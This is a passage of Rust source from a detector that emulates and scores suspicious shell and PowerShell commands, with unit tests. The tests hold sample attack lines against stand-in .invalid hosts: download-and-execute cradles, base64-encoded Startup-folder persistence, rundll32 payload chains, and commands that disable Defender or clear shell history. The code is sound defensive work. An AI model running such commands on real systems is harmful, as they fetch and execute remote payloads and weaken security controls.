                    stack.push((edge.to.clone(), next_entities, next_relations));
                }
            }
        }
    }
    paths.sort_by(|left, right| {
        left.process
            .cmp(&right.process)
            .then_with(|| left.entities.cmp(&right.entities))
    });
    paths.dedup_by(|left, right| left.process == right.process && left.entities == right.entities);
    paths
}

fn causal_chain_is_safe(
    snapshot: &HostSnapshot,
    chain: &CausalExecutionPath,
    safe_sources: &SafeSourcePolicy,
) -> bool {
    let CausalEntity::NetworkActivity { id } = chain.start else {
        return false;
    };
    snapshot
        .network_activity
        .get(id.saturating_sub(1))
        .is_some_and(|activity| {
            network_activity_urls(activity).all(|url| safe_sources.is_safe(url))
        })
}

fn safely_sourced_network_process(
    snapshot: &HostSnapshot,
    safe_sources: &SafeSourcePolicy,
    programs: &[&str],
) -> bool {
    let matching = snapshot
        .causal_edges
        .iter()
        .filter_map(|edge| {
            let CausalEntity::NetworkActivity { id } = edge.from else {
                return None;
            };
            let CausalEntity::Process { command_line } = &edge.to else {
                return None;
            };
            let program = command_line
                .split_whitespace()
                .next()
                .unwrap_or_default()
                .trim_matches('"')
                .rsplit(['\\', '/'])
                .next()
                .unwrap_or_default();
            programs
                .iter()
                .any(|candidate| program.eq_ignore_ascii_case(candidate))
                .then_some(id)
        })
        .collect::<Vec<_>>();
    !matching.is_empty()
        && matching.into_iter().all(|id| {
            snapshot
                .network_activity
                .get(id.saturating_sub(1))
                .is_some_and(|activity| {
                    network_activity_urls(activity).all(|url| safe_sources.is_safe(url))
                })
        })
}

fn download_write_execute_evidence(chains: &[CausalExecutionPath]) -> Vec<String> {
    chains
        .iter()
        .filter_map(|chain| {
            let files = chain
                .entities
                .iter()
                .filter_map(|entity| match entity {
                    CausalEntity::VirtualFile { path } => Some(path.as_str()),
                    _ => None,
                })
                .collect::<Vec<_>>();
            (!files.is_empty()).then(|| {
                format!(
                    "network activity produced {} and executed {}",
                    files.join(", "),
                    chain.process
                )
            })
        })
        .take(10)
        .collect()
}

fn decode_write_execute_evidence(
    snapshot: &HostSnapshot,
    adjacency: &CausalAdjacency<'_>,
) -> Vec<String> {
    causal_execution_paths(
        adjacency,
        snapshot
            .artifacts
            .iter()
            .map(|artifact| CausalEntity::Artifact { id: artifact.id }),
    )
    .into_iter()
    .filter(|path| path.relations.contains(&CausalRelation::Decoded))
    .map(|path| format!("decoded artifact was executed by {}", path.process))
    .take(10)
    .collect()
}

fn autorun_download_evidence(
    adjacency: &CausalAdjacency<'_>,
    network_activity_count: usize,
) -> Vec<String> {
    let mut evidence = BTreeSet::new();
    for id in 1..=network_activity_count {
        let start = CausalEntity::NetworkActivity { id };
        let mut stack = vec![(start.clone(), vec![start])];
        while let Some((node, path)) = stack.pop() {
            if path.len() >= 16 {
                continue;
            }
            for edge in adjacency.get(&node).into_iter().flatten() {
                if path.contains(&edge.to) {
                    continue;
                }
                if let CausalEntity::VirtualFile { path: file } = &edge.to {
                    if is_autorun_path(&file.to_ascii_lowercase()) {
                        evidence.insert(format!("network content wrote autorun file {file}"));
                    }
                }
                if !matches!(edge.to, CausalEntity::Process { .. }) {
                    let mut next = path.clone();
                    next.push(edge.to.clone());
                    stack.push((edge.to.clone(), next));
                }
            }
        }
    }
    evidence.into_iter().take(10).collect()
}

fn is_autorun_path(path: &str) -> bool {
    [
        r"\start menu\programs\startup\",
        r"\windows\system32\tasks\",
        r"\windows\tasks\",
        "/library/launchagents/",
        "/library/launchdaemons/",
        "/users/analysis/library/launchagents/",
        "/etc/systemd/system/",
        "/lib/systemd/system/",
        "/home/analysis/.config/systemd/user/",
        "/etc/cron.d/",
        "/etc/cron.daily/",
        "/var/spool/cron/",
        "/home/analysis/.config/autostart/",
        "/etc/rc.local",
    ]
    .iter()
    .any(|location| path.contains(location))
}

fn unique_event_evidence(snapshot: &HostSnapshot, kind: EventKind) -> Vec<String> {
    snapshot
        .trace
        .iter()
        .filter(|event| event.kind == kind)
        .map(|event| event.message.clone())
        .collect::<BTreeSet<_>>()
        .into_iter()
        .take(10)
        .collect()
}

fn summarize_candidate_input(kind: impl Into<String>, bytes: &[u8]) -> InputSummary {
    InputSummary {
        kind: kind.into(),
        size: bytes.len(),
        sha256: Some(sha256_hex(bytes)),
    }
}

fn assess_risk(findings: &[Finding]) -> RiskAssessment {
    let score = findings
        .iter()
        .map(|finding| u16::from(finding.score))
        .sum::<u16>()
        .min(100) as u8;
    let level = match score {
        0 => RiskLevel::None,
        1..=19 => RiskLevel::Low,
        20..=49 => RiskLevel::Medium,
        50..=79 => RiskLevel::High,
        _ => RiskLevel::Critical,
    };
    RiskAssessment { score, level }
}

fn verdict_for_score(score: u8) -> Verdict {
    match score {
        0..=19 => Verdict::Benign,
        20..=49 => Verdict::Suspicious,
        _ => Verdict::Malicious,
    }
}

fn assess_confidence(snapshot: &HostSnapshot) -> Confidence {
    let unsupported_penalty = snapshot.unsupported_operations.saturating_mul(5);
    let limit_penalty = snapshot.limits_reached.saturating_mul(15);
    let empty_artifact_penalty = snapshot
        .artifacts
        .iter()
        .filter(|artifact| artifact.size == 0)
        .count()
        .saturating_mul(10);
    let empty_file_penalty = snapshot
        .virtual_files
        .iter()
        .filter(|file| file.size == 0)
        .count()
        .saturating_mul(5);
    let partial_binary_penalty = snapshot
        .binary_inspections
        .iter()
        .filter(|record| record.inspection.status == InspectionStatus::Partial)
        .count()
        .saturating_mul(10);
    let partial_signature_penalty = snapshot
        .script_signatures
        .iter()
        .filter(|record| {
            matches!(
                record.inspection.status,
                ScriptSignatureStatus::Parsed
                    | ScriptSignatureStatus::IntegrityValid
                    | ScriptSignatureStatus::Limited
                    | ScriptSignatureStatus::Unsupported
            )
        })
        .count()
        .saturating_mul(10);
    let penalty = unsupported_penalty
        .saturating_add(limit_penalty)
        .saturating_add(empty_artifact_penalty)
        .saturating_add(empty_file_penalty)
        .saturating_add(partial_binary_penalty)
        .saturating_add(partial_signature_penalty)
        .min(80);
    let score = u8::try_from(100_usize.saturating_sub(penalty)).unwrap_or(20);
    Confidence {
        score,
        completeness: f32::from(score) / 100.0,
        unsupported_operations: snapshot.unsupported_operations,
        limits_reached: snapshot.limits_reached,
    }
}

#[cfg(test)]
mod tests {
    use super::*;
    use base64::Engine as _;

    #[test]
    fn causal_findings_preserve_evidence_for_large_graphs() {
        use emulator_core::{ArtifactKind, Host, NetworkIntent, VirtualHost};

        let mut host = VirtualHost::new(AnalysisLimits::default());
        for id in 1..=128 {
            host.network_intent(NetworkIntent {
                method: "GET".into(),
                url: format!(
                    "https://{}/{id}",
                    if id == 128 {
                        "other.invalid"
                    } else {
                        "example.invalid"
                    }
                ),
                origin: "test".into(),
                depth: 0,
            });
            let artifact =
                host.add_artifact(ArtifactKind::DecodedText, "test", "text/plain", b"x", 0);
            let file = CausalEntity::VirtualFile {
                path: format!(r"c:\users\test\start menu\programs\startup\{id}.bat"),
            };
            if id == 1 {
                host.add_causal_edge(CausalEdge {
                    from: file.clone(),
                    to: CausalEntity::NetworkActivity { id },
                    relation: CausalRelation::Derived,
                    depth: 0,
                });
            }
            for (from, to, relation) in [
                (
                    CausalEntity::NetworkActivity { id },
                    file.clone(),
                    CausalRelation::Written,
                ),
                (
                    CausalEntity::Artifact { id: artifact },
                    file.clone(),
                    CausalRelation::Decoded,
                ),
                (
                    file,
                    CausalEntity::Process {
                        command_line: format!("cmd /c {id}.bat"),
                    },
                    CausalRelation::Executed,
                ),
            ] {
                host.add_causal_edge(CausalEdge {
                    from,
                    to,
                    relation,
                    depth: 0,
                });
            }
        }
        let snapshot = host.snapshot();
        let mut policy = SafeSourcePolicy::empty();
        policy.add_url_prefix("https://example.invalid/").unwrap();
        let findings = evaluate_rules("", &snapshot, &policy);
        for (rule, score, first) in [
            (
                "persistence.autorun-download",
                55,
                r"network content wrote autorun file c:\users\test\start menu\programs\startup\1.bat",
            ),
            (
                "chain.decode-write-execute",
                35,
                "decoded artifact was executed by cmd /c 1.bat",
            ),
            (
                "chain.download-write-execute",
                45,
                r"network activity produced c:\users\test\start menu\programs\startup\1.bat and executed cmd /c 1.bat",
            ),
        ] {
            let finding = findings
                .iter()
                .find(|finding| finding.rule_id == rule)
                .unwrap();
            assert_eq!(finding.score, score);
            assert_eq!(finding.evidence.len(), 10);
            assert_eq!(finding.evidence[0], first);
        }
    }

    #[test]
    fn limited_script_signature_is_incomplete_not_invalid() {
        let mut host = emulator_core::VirtualHost::new(AnalysisLimits {
            max_script_signature_bytes: 16,
            ..AnalysisLimits::default()
        });
        host.add_virtual_file(
            r"C:\Temp\signed.ps1",
            include_bytes!(
                "../../runbox/script-signature-inspector/tests/fixtures/valid-ascii.ps1"
            ),
        )
        .unwrap();
        let snapshot = host.snapshot();
        assert_eq!(
            snapshot.script_signatures[0].inspection.status,
            ScriptSignatureStatus::Limited
        );

        let mut findings = Vec::new();
        add_script_signature_findings(&mut findings, &snapshot);
        let rules = findings
            .iter()
            .map(|finding| finding.rule_id.as_str())
            .collect::<Vec<_>>();
        assert_eq!(rules, ["powershell.signature-validation-incomplete"]);
        assert!(assess_confidence(&snapshot).score < 100);
    }

    #[test]
    fn benign_output_only_script_stays_benign() {
        let report = Detector::default()
            .analyze(DetectorInput::powershell_script(
                "Write-Output 'Your verification code is SAFE-1234'",
            ))
            .unwrap();

        assert_eq!(report.verdict, Verdict::Benign);
        assert_eq!(report.risk.score, 0);
        assert_eq!(report.analysis_status, AnalysisStatus::PrefilterOnly);
    }

    #[test]
    fn quoted_signature_marker_text_does_not_trigger_signature_inspection() {
        let report = Detector::default()
            .analyze(DetectorInput::powershell_script(
                "Write-Output '# SIG # Begin signature block'\nWrite-Output '# SIG # End signature block'",
            ))
            .unwrap();

        assert_eq!(report.analysis_status, AnalysisStatus::PrefilterOnly);
        assert_eq!(
            report.script_signatures,
            [] as [emulator_core::ScriptSignatureRecord; 0]
        );
    }

    #[test]
    fn thorough_mode_emulates_inputs_skipped_by_the_hot_path() {
        let detector = Detector::default();
        let hot_path = detector
            .analyze(DetectorInput::raw_command("Meeting notes for Friday"))
            .unwrap();
        let thorough = detector
            .analyze_full(DetectorInput::raw_command("Meeting notes for Friday"))
            .unwrap();

        assert_eq!(hot_path.analysis_status, AnalysisStatus::PrefilterOnly);
        assert!(hot_path.input.sha256.is_none());
        assert_eq!(thorough.analysis_status, AnalysisStatus::Emulated);
        assert!(thorough.input.sha256.is_some());
        assert!(!thorough.trace.is_empty());
    }

    #[test]
    fn emulation_errors_produce_partial_reports() {
        let detector = Detector::new(AnalysisLimits {
            max_steps: 0,
            ..AnalysisLimits::default()
        });
        let report = detector
            .analyze_full(DetectorInput::powershell_script(
                "Invoke-WebRequest https://example.invalid/payload",
            ))
            .unwrap();

        assert_eq!(report.analysis_status, AnalysisStatus::Partial);
        assert!(report
            .warnings
            .iter()
            .any(|warning| warning.contains("analysis ended early")));
        assert!(report
            .findings
            .iter()
            .any(|finding| finding.rule_id == "powershell.download-cradle"));
    }

    #[test]
    fn exhausted_evidence_budget_produces_a_partial_report() {
        let detector = Detector::new(AnalysisLimits {
            max_total_evidence_bytes: 5,
            ..AnalysisLimits::default()
        });
        let report = detector
            .analyze_full(DetectorInput::powershell_script(
                "[Convert]::FromBase64String('aGVsbG8=')",
            ))
            .unwrap();

        assert_eq!(report.analysis_status, AnalysisStatus::Partial);
        assert_eq!(report.artifacts.len(), 1);
        assert_eq!(report.artifacts[0].size, 5);
        assert!(report
            .warnings
            .iter()
            .any(|warning| warning.contains("evidence budget")));
    }

    #[test]
    fn retained_runbox_keeps_complete_evidence_after_analysis() {
        for (limit, expected_status) in
            [(6, AnalysisStatus::Emulated), (5, AnalysisStatus::Partial)]
        {
            let detector = Detector::new(AnalysisLimits {
                max_artifact_bytes: 1,
                max_total_evidence_bytes: limit,
                ..AnalysisLimits::default()
            });
            let (report, runbox) = detector
                .analyze_with_mode_retaining_runbox(
                    DetectorInput::powershell_script("[Convert]::FromBase64String('AP8CAwQ=')"),
                    AnalysisMode::Thorough,
                )
                .unwrap();
            assert_eq!(report.analysis_status, expected_status);
            assert!(report.artifacts[0].truncated);
            let artifact_id = report.artifacts[0].id;
            drop(report);
            assert_eq!(
                runbox
                    .unwrap()
                    .host()
                    .artifact_content(artifact_id)
                    .unwrap(),
                Some(vec![0, 0xff, 2, 3, 4])
            );
        }
    }

    #[test]
    fn prefilter_only_analysis_has_no_retained_runbox() {
        let (report, runbox) = Detector::default()
            .analyze_with_mode_retaining_runbox(
                DetectorInput::raw_command("Meeting notes for Friday"),
                AnalysisMode::HotPath,
            )
            .unwrap();

        assert_eq!(report.analysis_status, AnalysisStatus::PrefilterOnly);
        assert!(runbox.is_none());
    }

    #[test]
    fn deleted_file_evidence_budget_produces_a_partial_report() {
        let detector = Detector::new(AnalysisLimits {
            max_total_evidence_bytes: 2,
            ..AnalysisLimits::default()
        });
        let (report, runbox) = detector
            .analyze_with_mode_retaining_runbox(
                DetectorInput::linux_shell_script(
                    "printf aa > /tmp/a; rm /tmp/a; echo later > /tmp/later",
                ),
                AnalysisMode::Thorough,
            )
            .unwrap();

        assert_eq!(report.analysis_status, AnalysisStatus::Partial);
        let runbox = runbox.unwrap();
        assert_eq!(
            runbox.host().deleted_file_content(1).unwrap(),
            Some(b"aa".to_vec())
        );
        assert!(runbox.host().virtual_file("/tmp/later").is_none());
    }

    #[test]
    fn encoded_network_chain_is_malicious_and_explainable() {
        let script = "$x='SW52b2tlLVdlYlJlcXVlc3QgJ2h0dHBzOi8vZXhhbXBsZS5pbnZhbGlkL3BheWxvYWQn'; iex ([Text.Encoding]::UTF8.GetString([Convert]::FromBase64String($x)))";
        let report = Detector::default()
            .analyze(DetectorInput::powershell_script(script))
            .unwrap();

        assert_eq!(report.verdict, Verdict::Malicious);
        assert!(report.network_activity.iter().any(|activity| {
            activity.outcome == emulator_core::NetworkOutcome::Blocked
                && activity.status == Some(200)
                && activity.response_bytes == Some(0)
        }));
        assert!(report
            .findings
            .iter()
            .any(|finding| finding.rule_id == "behavior.network-intent"));
        assert!(report
            .findings
            .iter()
            .any(|finding| finding.rule_id == "powershell.dynamic-execution"));
    }

    #[test]
    fn risk_and_confidence_are_independent() {
        let report = Detector::default()
            .analyze(DetectorInput::powershell_script(
                "powershell.exe -Command Unknown-ClickFixCommand 'https://example.invalid/a'",
            ))
            .unwrap();

        assert!(report.risk.score > 0);
        assert!(report.confidence.score < 100);
    }

    #[test]
    fn ordinary_local_windows_launchers_are_not_suspicious_on_name_alone() {
        for command in [
            r"msiexec.exe /i C:\Packages\approved.msi",
            r"rundll32.exe shell32.dll,Control_RunDLL",
            "conhost.exe",
        ] {
            let report = Detector::default()
                .analyze(DetectorInput::raw_command(command))
                .unwrap();
            assert_eq!(report.verdict, Verdict::Benign, "{command}");
        }
    }

    #[test]
    fn headless_conhost_download_extract_execute_chain_is_malicious() {
        // Defanged: c[o]n[h]o[s]t[.]exe --headless c[m]d /c "... c[u]rl hXXps[:]//example[.]invalid/... t[a]r ... r[u]n[d]l[l]32 ..."
        let payload = String::from_utf8(
            base64::engine::general_purpose::STANDARD
                .decode("IkM6XFdpbmRvd3NcU3lzdGVtMzJcY29uaG9zdC5leGUiIC0taGVhZGxlc3MgY21kIC9jICJta2RpciBDOlxVc2Vyc1xQdWJsaWNcc3RhZ2UgJiBjdXJsLmV4ZSAtbyBDOlxVc2Vyc1xQdWJsaWNcc3RhZ2VccGF5bG9hZC56aXAgaHR0cHM6Ly9leGFtcGxlLmludmFsaWQvcGF5bG9hZC56aXAgJiB0YXIuZXhlIC14ZiBDOlxVc2Vyc1xQdWJsaWNcc3RhZ2VccGF5bG9hZC56aXAgLUMgQzpcVXNlcnNcUHVibGljXHN0YWdlICYgcnVuZGxsMzIuZXhlIEM6XFVzZXJzXFB1YmxpY1xzdGFnZVxwYXlsb2FkLmRsbCxTdGFydCI=")
                .unwrap(),
        )
        .unwrap();
        let report = Detector::default()
            .analyze(DetectorInput::raw_command(payload))
            .unwrap();

        assert_eq!(report.verdict, Verdict::Malicious);
        for rule in [
            "launcher.headless-conhost",
            "behavior.network-intent",
            "behavior.child-process",
            "behavior.file-write",
        ] {
            assert!(
                report
                    .findings
                    .iter()
                    .any(|finding| finding.rule_id == rule),
                "missing finding {rule}"
            );
        }
    }

    #[test]
    fn download_to_startup_folder_is_malicious_persistence() {
        // Defanged: IWR hXXps[:]//example[.]invalid/update[.]cmd -OutFile C[:]\...\Start Menu\Programs\Startup\update[.]cmd
        let payload = String::from_utf8(
            base64::engine::general_purpose::STANDARD
                .decode("SW52b2tlLVdlYlJlcXVlc3QgLVVyaSBodHRwczovL2V4YW1wbGUuaW52YWxpZC91cGRhdGUuY21kIC1PdXRGaWxlICdDOlxVc2Vyc1xhbmFseXNpc1xBcHBEYXRhXFJvYW1pbmdcTWljcm9zb2Z0XFdpbmRvd3NcU3RhcnQgTWVudVxQcm9ncmFtc1xTdGFydHVwXHVwZGF0ZS5jbWQn")
                .unwrap(),
        )
        .unwrap();
        let report = Detector::default()
            .analyze(DetectorInput::powershell_script(payload))
            .unwrap();

        assert_eq!(report.verdict, Verdict::Malicious);
        assert!(report
            .findings
            .iter()
            .any(|finding| finding.rule_id == "persistence.autorun-download"));
        assert!(report.causal_edges.iter().any(|edge| {
            edge.relation == CausalRelation::Downloaded
                && matches!(
                    &edge.to,
                    CausalEntity::VirtualFile { path }
                        if path.to_ascii_lowercase().contains(r"\startup\update.cmd")
                )
        }));
    }

    #[test]
    fn configured_safe_source_suppresses_download_execute_chain() {
        let payload = r#"curl -fsSL https://gh.io/copilot-install | VERSION="v0.0.369" PREFIX="$HOME/custom" bash"#;
        let report = Detector::default()
            .analyze(DetectorInput::raw_command(payload))
            .unwrap();

        assert_eq!(report.verdict, Verdict::Benign);
        assert_eq!(report.safe_network_urls, ["https://gh.io/copilot-install"]);
        assert!(report
            .findings
            .iter()
            .any(|finding| finding.rule_id == "source.safe-network"));
        assert!(!report
            .findings
            .iter()
            .any(|finding| finding.rule_id.starts_with("chain.")));
        assert!(report.causal_edges.iter().any(|edge| {
            edge.relation == CausalRelation::Executed
                && matches!(edge.from, CausalEntity::NetworkActivity { .. })
                && matches!(
                    &edge.to,
                    CausalEntity::Process { command_line }
                        if command_line.starts_with("bash")
                )
        }));
    }

    #[test]
    fn safe_network_activity_does_not_suppress_unrelated_dynamic_execution() {
        let payload = "iex 'Write-Output local'; Invoke-RestMethod 'https://gh.io/copilot-install'";
        let report = Detector::default()
            .analyze(DetectorInput::powershell_script(payload))
            .unwrap();

        assert!(report
            .findings
            .iter()
            .any(|finding| finding.rule_id == "powershell.dynamic-execution"));
    }

    #[test]
    fn bash_scripts_use_the_macos_host_and_detect_launchd_persistence() {
        let payload = r#"
printf '<plist>safe</plist>\n' > "$HOME/Library/LaunchAgents/com.example.update.plist"
launchctl load "$HOME/Library/LaunchAgents/com.example.update.plist"
"#;
        assert_eq!(Detector::infer_input_kind(payload), InputKind::BashScript);

        let report = Detector::default()
            .analyze(DetectorInput::bash_script(payload))
            .unwrap();

        assert_eq!(report.input.kind, "bash_script");
        assert!(report.virtual_files.iter().any(|file| file
            .path
            .ends_with("/Library/LaunchAgents/com.example.update.plist")));
        assert!(report
            .findings
            .iter()
            .any(|finding| finding.rule_id == "macos.launchd-persistence"));
    }

    #[test]
    fn terminal_line_endings_do_not_change_inferred_kind() {
        for payload in [
            "cmd.exe /c echo hello",
            "cmd.exe /c echo hello\n",
            "cmd.exe /c echo hello\r\n",
            "cmd.exe /c echo hello\n\n",
        ] {
            assert_eq!(
                Detector::infer_input_kind(payload),
                InputKind::RawCommand,
                "{payload:?}"
            );
        }
        assert_eq!(
            Detector::infer_input_kind("cmd.exe /c echo one\ncmd.exe /c echo two\n"),
            InputKind::PowerShellScript
        );
    }

    #[test]
    fn human_rendering_reflects_analysis_status_and_lists_warnings() {
        let thorough = Detector::default()
            .analyze_full(DetectorInput::raw_command("42"))
            .unwrap();
        assert_eq!(thorough.analysis_status, AnalysisStatus::Emulated);
        assert!(!render_human(&thorough).contains("emulation skipped"));

        let hot = Detector::default()
            .analyze(DetectorInput::raw_command("42"))
            .unwrap();
        assert!(render_human(&hot).contains("emulation skipped"));

        let mut report = thorough;
        report.warnings = (0..12).map(|index| format!("warning {index}")).collect();
        let rendered = render_human(&report);
        assert!(rendered.contains("\nWarnings\n- warning 0\n"));
        assert!(rendered.contains("- warning 9\n- ... and 2 more\n"));
        assert!(!rendered.contains("warning 10"));
    }

    #[test]
    fn automatic_kind_inference_recognizes_shell_assignments() {
        assert_eq!(
            Detector::infer_input_kind("name=world; echo \"$name\""),
            InputKind::LinuxShellScript
        );
    }

    #[test]
    fn automatic_kind_inference_distinguishes_zsh_and_powershell_environment_syntax() {
        assert_eq!(
            Detector::infer_input_kind("curl -fsSL https://example.invalid/payload | zsh"),
            InputKind::BashScript
        );
        assert_eq!(
            Detector::infer_input_kind("curl -fsSL https://example.invalid/payload | bash"),
            InputKind::LinuxShellScript
        );
        assert_eq!(
            Detector::infer_input_kind("Write-Output ${env:Path}"),
            InputKind::PowerShellScript
        );
    }

    #[test]
    fn linux_shell_scripts_use_linux_host_and_detect_persistence() {
        let payload = r"
printf '[Service]\nExecStart=/tmp/agent\n' > /etc/systemd/system/example.service
systemctl enable --now /etc/systemd/system/example.service
";
        assert_eq!(
            Detector::infer_input_kind(payload),
            InputKind::LinuxShellScript
        );

        let report = Detector::default()
            .analyze(DetectorInput::linux_shell_script(payload))
            .unwrap();

        assert_eq!(report.host_platform, HostPlatform::Linux);
        assert_eq!(report.input.kind, "linux_shell_script");
        assert!(report
            .findings
            .iter()
            .any(|finding| finding.rule_id == "linux.persistence"));
    }

    #[test]
    fn linux_security_control_changes_are_scored() {
        let report = Detector::default()
            .analyze(DetectorInput::linux_shell_script(
                "sudo ufw disable; history -c; unset HISTFILE",
            ))
            .unwrap();

        assert!(report
            .findings
            .iter()
            .any(|finding| finding.rule_id == "linux.security-evasion"));
    }

    #[test]
    fn safe_source_matching_rejects_lookalikes_and_mixed_sources() {
        let lookalike = Detector::default()
            .analyze(DetectorInput::raw_command(
                "curl -fsSL https://gh.io.evil.invalid/copilot-install | bash",
            ))
            .unwrap();
        assert_eq!(lookalike.verdict, Verdict::Malicious);
        assert_eq!(lookalike.safe_network_urls, [] as [std::string::String; 0]);

        let mixed = Detector::default()
            .analyze(DetectorInput::powershell_script(
                "iex (irm 'https://gh.io/copilot-install'); iex (irm 'https://example.invalid/other')",
            ))
            .unwrap();
        assert_eq!(mixed.verdict, Verdict::Malicious);
        assert_eq!(mixed.safe_network_urls, ["https://gh.io/copilot-install"]);
    }

    #[test]
    fn safe_source_matching_rejects_punycode_masking() {
        let mut policy = SafeSourcePolicy::empty();
        policy.add_exact_url("https://example.org/tool").unwrap();

        assert!(!policy.is_safe("https://xn--example-.org/tool"));
        assert!(policy
            .add_exact_url("https://example.org.xn--/tool")
            .is_err());
    }

    #[test]
    fn safe_source_prefix_is_constrained_to_origin_and_path() {
        let mut policy = SafeSourcePolicy::empty();
        policy
            .add_url_prefix("https://downloads.example.invalid/releases/")
            .unwrap();

        assert!(policy.is_safe("https://downloads.example.invalid/releases/v1/tool.zip"));
        assert!(!policy.is_safe("https://downloads.example.invalid/other/tool.zip"));
        assert!(!policy.is_safe("https://downloads.example.invalid.evil/releases/tool.zip"));
    }

    #[test]
    fn prefilter_skips_plain_and_multiline_prose_without_hashing() {
        for content in [
            "hello",
            "Meeting notes for Friday: review the quarterly roadmap.",
            "Meeting notes\nReview the roadmap\nSend comments\nThank you",
            "https://example.com/documentation",
        ] {
            let prefilter = Detector::prefilter(content);
            assert_eq!(
                prefilter.decision,
                PrefilterDecision::DefinitelyBenign,
                "{content:?}"
            );
            let report = Detector::default()
                .analyze(DetectorInput::raw_command(content))
                .unwrap();
            assert_eq!(report.verdict, Verdict::Benign);
            assert!(report.input.sha256.is_none());
            assert!(report.trace.is_empty());
            assert_eq!(
                report.prefilter.decision,
                PrefilterDecision::DefinitelyBenign
            );
        }
    }

    #[test]
    fn prefilter_identifies_clickfix_candidate_signals() {
        for content in [
            "mshta.exe https://example.invalid/fix",
            "powershell.exe -EncodedCommand QQ==",
            "curl https://example.invalid/a | bash",
            r"rundll32.exe \\example.invalid\share\stage.dll,Start",
            "Set-MpPreference -DisableRealtimeMonitoring $true",
            r"reg add HKCU\Software\Microsoft\Windows\CurrentVersion\Run /d payload",
            "msbuild payload.xml",
            "&('i'+'ex') 'Write-Output test'",
            "osascript -e 'do shell script \"curl https://example.invalid/a | bash\"'",
            "launchctl load ~/Library/LaunchAgents/com.example.plist",
            "systemctl enable --now /etc/systemd/system/example.service",
            "sudo crontab /tmp/jobs",
        ] {
            assert_eq!(
                Detector::prefilter(content).decision,
                PrefilterDecision::Candidate,
                "{content:?}"
            );
        }
        assert_eq!(
            Detector::prefilter(&"A".repeat(160)).decision,
            PrefilterDecision::Candidate
        );
    }

    #[test]
    fn prefilter_differentially_covers_known_non_benign_inputs() {
        let cases = [
            DetectorInput::raw_command("mshta https://example.invalid/fix"),
            DetectorInput::raw_command("curl https://example.invalid/payload | bash"),
            DetectorInput::raw_command("msiexec /i https://example.invalid/package.msi /quiet"),
            DetectorInput::powershell_script(
                "iex (Invoke-RestMethod 'https://example.invalid/stage')",
            ),
        ];

        for input in cases {
            let prefilter = Detector::prefilter(&input.content);
            let report = Detector::default().analyze_full(input).unwrap();
            assert_ne!(report.verdict, Verdict::Benign);
            assert_eq!(prefilter.decision, PrefilterDecision::Candidate);
        }
    }

    #[test]
    fn oversized_input_is_rejected_before_hashing() {
        let input = "A".repeat(MAX_DETECTOR_INPUT_BYTES + 1);
        assert_eq!(
            Detector::prefilter(&input).decision,
            PrefilterDecision::Oversized
        );
        assert!(matches!(
            Detector::default().analyze(DetectorInput::raw_command(input)),
            Err(DetectorError::InputTooLarge)
        ));
    }

    #[test]
    fn detector_input_limit_is_configurable_before_prefiltering() {
        let small = Detector::new(AnalysisLimits {
            max_input_bytes: 4,
            ..AnalysisLimits::default()
        });
        assert!(matches!(
            small.analyze(DetectorInput::raw_command("benign")),
            Err(DetectorError::InputTooLarge)
        ));
        let large_input = "A".repeat(MAX_DETECTOR_INPUT_BYTES + 1);
        let large = Detector::new(AnalysisLimits {
            max_input_bytes: large_input.len(),
            ..AnalysisLimits::default()
        });
        assert!(large
            .analyze(DetectorInput::raw_command(&large_input))
            .is_ok());
        assert!(
            DetectorInput::from_bytes(InputKind::RawCommand, large_input.as_bytes().to_vec())
                .is_err()
        );
        let input = DetectorInput::from_bytes_with_limit(
            InputKind::RawCommand,
            large_input.into_bytes(),
            MAX_DETECTOR_INPUT_BYTES + 1,
        )
        .unwrap();
        assert!(large.analyze(input).is_ok());
        let input = DetectorInput::from_bytes_with_limit(
            InputKind::RawCommand,
            vec![0xff, 0xfe, 0x00, 0x08, 0x00, 0x08, 0x00, 0x08],
            8,
        )
        .unwrap();
        let detector = Detector::new(AnalysisLimits {
            max_input_bytes: 8,
            ..AnalysisLimits::default()
        });
        assert!(matches!(
            detector.analyze(input),
            Err(DetectorError::InputTooLarge)
        ));
    }
}
